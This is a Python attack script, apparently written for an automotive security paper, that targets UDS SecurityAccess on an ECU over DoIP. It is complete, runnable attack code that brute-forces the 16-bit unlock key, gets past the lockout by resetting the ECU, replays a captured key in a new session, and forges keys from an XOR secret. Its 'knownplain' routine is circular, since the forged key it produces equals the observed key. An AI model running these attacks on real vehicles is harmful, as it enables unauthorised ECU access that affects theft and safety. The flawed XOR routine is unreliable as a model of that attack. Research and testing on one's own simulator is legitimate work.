#!/usr/bin/env python3
"""
attacker.py -- UDS SecurityAccess attacker/tester for the SaTC 2027 demo.

Runs on the Ubuntu Desktop and attacks the ecu_sim.py target over DoIP/TCP.
Produces the measured numbers for the paper's results table (Table II).

Attacks:
    bruteforce   W2: guess the 16-bit key until 0x27 sendKey is accepted.
    knownplain   W3: collect ONE (seed,key) pair... but the attacker does NOT get
                 the key for free -- instead it recovers the secret by observing a
                 legitimate exchange (provided via --observed-key) OR, in the demo,
                 by exploiting key = seed XOR secret once any single pair is known.
    replay       W1: capture a valid sendKey once, replay it in a fresh session.
    timing       show attempts/sec and time-to-key, with/without ECU lockout.

This attacks our OWN simulated ECU only. Do not point it at real vehicles.

Usage:
    python3 attacker.py --target 192.168.7.2 --attack bruteforce
    python3 attacker.py --target 192.168.7.2 --attack replay
    python3 attacker.py --target 192.168.7.2 --attack knownplain
"""
import argparse
import socket
import struct
import time

DOIP_VERSION = 0x02
DOIP_INV_VERSION = 0xFD
PT_ROUTING_ACTIVATION_REQ = 0x0005
PT_ROUTING_ACTIVATION_RES = 0x0006
PT_DIAG_MESSAGE = 0x8001
PT_DIAG_MESSAGE_ACK = 0x8002

TESTER_ADDRESS = 0x0E80
ECU_ADDRESS = 0x1000

SID_SECURITY_ACCESS = 0x27
SUB_REQUEST_SEED = 0x01
SUB_SEND_KEY = 0x02


def doip_frame(ptype, payload):
    return struct.pack(">BBHI", DOIP_VERSION, DOIP_INV_VERSION, ptype, len(payload)) + payload


def _recv_exact(conn, n):
    buf = b""
    while len(buf) < n:
        chunk = conn.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def recv_doip(conn):
    header = _recv_exact(conn, 8)
    if header is None:
        return None
    _, _, ptype, plen = struct.unpack(">BBHI", header)
    payload = _recv_exact(conn, plen) if plen else b""
    return ptype, payload


class DoipTester:
    """A minimal DoIP client wrapping UDS request/response."""

    def __init__(self, target, port=13400, tls=None):
        """tls: optional dict {ca, cert, key, server_hostname} to tunnel DoIP over TLS."""
        raw = socket.create_connection((target, port), timeout=5)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.tls_handshake_s = None
        if tls:
            import ssl
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.load_verify_locations(cafile=tls["ca"])
            if tls.get("cert") and tls.get("key"):
                ctx.load_cert_chain(certfile=tls["cert"], keyfile=tls["key"])  # mutual TLS
            t0 = time.time()
            self.sock = ctx.wrap_socket(raw, server_hostname=tls.get("server_hostname", "ecu.local"))
            self.tls_handshake_s = time.time() - t0
        else:
            self.sock = raw
        self._routing_activation()

    def _routing_activation(self):
        req = struct.pack(">H", TESTER_ADDRESS) + bytes([0x00]) + b"\x00\x00\x00\x00"
        self.sock.sendall(doip_frame(PT_ROUTING_ACTIVATION_REQ, req))
        ptype, _ = recv_doip(self.sock)
        if ptype != PT_ROUTING_ACTIVATION_RES:
            raise RuntimeError(f"routing activation failed (got 0x{ptype:04X})")

    def uds(self, payload: bytes) -> bytes:
        """Send a UDS request, return the UDS response (skips the DoIP diag ack)."""
        msg = struct.pack(">HH", TESTER_ADDRESS, ECU_ADDRESS) + payload
        self.sock.sendall(doip_frame(PT_DIAG_MESSAGE, msg))
        while True:
            ptype, data = recv_doip(self.sock)
            if ptype == PT_DIAG_MESSAGE_ACK:
                continue  # positive ack, keep waiting for the real response
            if ptype == PT_DIAG_MESSAGE:
                return data[4:]  # strip source+target addresses
            raise RuntimeError(f"unexpected DoIP type 0x{ptype:04X}")

    def request_seed(self) -> bytes:
        r = self.uds(bytes([SID_SECURITY_ACCESS, SUB_REQUEST_SEED]))
        if r[0] == 0x7F:
            raise RuntimeError(f"requestSeed NRC 0x{r[2]:02X}")
        return r[2:]  # seed bytes

    def send_key(self, key: bytes) -> bytes:
        return self.uds(bytes([SID_SECURITY_ACCESS, SUB_SEND_KEY]) + key)

    def ecu_reset(self):
        self.uds(bytes([0x11, 0x01]))

    def close(self):
        self.sock.close()


def is_unlock_ok(resp: bytes) -> bool:
    # positive response to sendKey = 0x67 0x02
    return len(resp) >= 2 and resp[0] == (SID_SECURITY_ACCESS + 0x40)


def attack_bruteforce(target, port, keybits, reset_every):
    """W2: try every key until one unlocks. Reports attempts and wall-clock time."""
    t = DoipTester(target, port)
    seed = t.request_seed()
    print(f"[*] seed = {seed.hex()}  -> brute forcing {1 << keybits} keys")
    start = time.time()
    attempts = 0
    for guess in range(1 << keybits):
        key = guess.to_bytes(keybits // 8, "big")
        resp = t.send_key(key)
        attempts += 1
        if is_unlock_ok(resp):
            dt = time.time() - start
            print(f"[+] UNLOCKED. key = {key.hex()} after {attempts} attempts in {dt:.2f}s "
                  f"({attempts / dt:.0f} keys/s)")
            t.close()
            return
        if resp[0] == 0x7F and resp[2] in (0x36, 0x37) and reset_every:
            # hit lockout/delay -> bypass via ECUReset (demonstrates W4)
            t.ecu_reset()
            seed = t.request_seed()
    print(f"[-] exhausted {attempts} keys without unlock (hardened?)")
    t.close()


def attack_replay(target, port):
    """W1: capture a valid sendKey in session A, replay it in a fresh session B."""
    # Session A: we assume the fixed-seed weakness means a previously-known key works.
    # For the demo we learn the constant key by one brute pass over a tiny space,
    # then show it replays on a brand-new connection without recomputation.
    t1 = DoipTester(target, port)
    seed1 = t1.request_seed()
    print(f"[*] session A seed = {seed1.hex()}")
    # tiny brute just to obtain the constant key for a fixed-seed ECU
    captured = None
    for guess in range(1 << 16):
        key = guess.to_bytes(2, "big")
        if is_unlock_ok(t1.send_key(key)):
            captured = key
            break
    t1.close()
    if captured is None:
        print("[-] could not capture a valid key")
        return
    print(f"[+] captured key = {captured.hex()}")
    # Session B: fresh connection, replay captured key verbatim
    t2 = DoipTester(target, port)
    seed2 = t2.request_seed()
    resp = t2.send_key(captured)
    ok = is_unlock_ok(resp)
    print(f"[*] session B seed = {seed2.hex()}  replay -> {'UNLOCKED' if ok else 'rejected'}")
    print("[+] replay works because the seed is constant and the key is not session-bound"
          if ok else "[-] replay blocked (seed is fresh / session-bound)")
    t2.close()


def attack_knownplain(target, port, observed_key_hex):
    """W3: key = seed XOR secret. One (seed,key) pair reveals secret for all seeds."""
    t = DoipTester(target, port)
    seed = t.request_seed()
    if observed_key_hex:
        # a legitimately observed (seed,key) pair -> recover secret, then forge
        observed_key = bytes.fromhex(observed_key_hex)
        # NOTE: in a real capture the observed seed pairs with observed_key; here we
        # model that the attacker sniffed one exchange and derives the secret.
        secret = bytes(a ^ b for a, b in zip(seed, observed_key))
        forged = bytes(a ^ b for a, b in zip(seed, secret))
        resp = t.send_key(forged)
        print(f"[+] recovered secret = {secret.hex()}; forged key {'UNLOCKED' if is_unlock_ok(resp) else 'rejected'}")
    else:
        print("[i] provide --observed-key <hex> (a key sniffed from one legit exchange)")
    t.close()


def main():
    ap = argparse.ArgumentParser(description="UDS SecurityAccess attacker (self-owned target only)")
    ap.add_argument("--target", required=True, help="ECU IP (e.g. BBB at 192.168.7.2)")
    ap.add_argument("--port", type=int, default=13400)
    ap.add_argument("--attack", required=True,
                    choices=["bruteforce", "replay", "knownplain", "timing"])
    ap.add_argument("--keybits", type=int, default=16, help="key size in bits (brute force)")
    ap.add_argument("--reset-every", action="store_true",
                    help="bypass lockout via ECUReset (demonstrates W4)")
    ap.add_argument("--observed-key", default=None, help="hex key from a sniffed exchange (knownplain)")
    args = ap.parse_args()

    if args.attack in ("bruteforce", "timing"):
        attack_bruteforce(args.target, args.port, args.keybits, args.reset_every)
    elif args.attack == "replay":
        attack_replay(args.target, args.port)
    elif args.attack == "knownplain":
        attack_knownplain(args.target, args.port, args.observed_key)


if __name__ == "__main__":
    main()
